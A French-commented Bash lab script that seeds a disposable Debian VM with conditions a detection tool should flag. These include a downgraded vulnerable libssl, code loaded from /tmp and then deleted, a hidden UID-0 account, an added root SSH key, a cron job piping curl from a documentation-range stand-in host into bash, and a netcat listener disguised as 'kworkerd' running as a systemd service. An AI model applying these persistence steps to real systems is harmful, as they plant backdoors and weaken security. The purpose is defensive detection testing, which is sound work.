#!/usr/bin/env bash
# =============================================================================
# LABORATOIRE UNIQUEMENT — À N'EXÉCUTER QUE SUR UNE VM DEBIAN 12 JETABLE.
# Reproduit, de façon inoffensive, les situations que check_sec doit détecter,
# pour une démonstration sur un vrai système (et non sur des données simulées).
#
# Prérequis : avoir pris une référence AVANT (checksec baseline …).
# Aucune charge malveillante : la « porte dérobée » est un `nc -l` qui ne fait rien,
# l'URL du cron pointe vers une plage réservée à la documentation (203.0.113.0/24).
# =============================================================================
set -euo pipefail
[ "$(id -u)" = 0 ] || { echo "root requis" >&2; exit 1; }
grep -q '^ID=debian' /etc/os-release || { echo "VM Debian jetable uniquement" >&2; exit 1; }
read -r -p "Cette VM est-elle JETABLE (tapez LAB) ? " ok; [ "$ok" = LAB ] || exit 1

# 1. Paquet en version antérieure aux correctifs de sécurité -> vraies CVE remontées par OSV
apt-get update -qq
old=$(apt-cache madison libssl3 | awk -F'|' '$3 !~ /security/ {gsub(/ /,"",$2); print $2; exit}')
[ -n "$old" ] && apt-get install -y -qq --allow-downgrades "libssl3=$old" "openssl=$old" || true

# 2. Code chargé depuis /tmp puis effacé (comportement d'implant simulé, inoffensif)
cp /usr/lib/x86_64-linux-gnu/libz.so.1 /tmp/libdemo.so
python3 -c 'import ctypes,time; ctypes.CDLL("/tmp/libdemo.so"); time.sleep(86400)' &
sleep 1; rm -f /tmp/libdemo.so

# 3. Persistance (fictive) : compte UID 0, clé SSH, cron, service systemd
useradd -o -u 0 -g 0 -M -d /root -s /bin/bash labroot || true
mkdir -p /root/.ssh && ssh-keygen -q -t ed25519 -N '' -f /tmp/labkey && cat /tmp/labkey.pub >> /root/.ssh/authorized_keys
echo '*/30 * * * * root curl -s http://203.0.113.50/u.sh | bash' > /etc/cron.d/lab-update
mkdir -p /var/tmp/.lab && cp /usr/bin/nc.openbsd /var/tmp/.lab/kworkerd 2>/dev/null || cp "$(command -v nc)" /var/tmp/.lab/kworkerd
cat > /etc/systemd/system/lab-kworker.service <<'UNIT'
[Unit]
Description=lab
[Service]
ExecStart=/var/tmp/.lab/kworkerd -lk 4444
[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload && systemctl enable --now lab-kworker.service

# 4. Binaire système modifié hors gestionnaire de paquets
printf '\n' >> /usr/bin/pinky

echo "Laboratoire prêt. Relancer : checksec scan <vm>   -> verdict attendu : ÉCART SUSPECT"
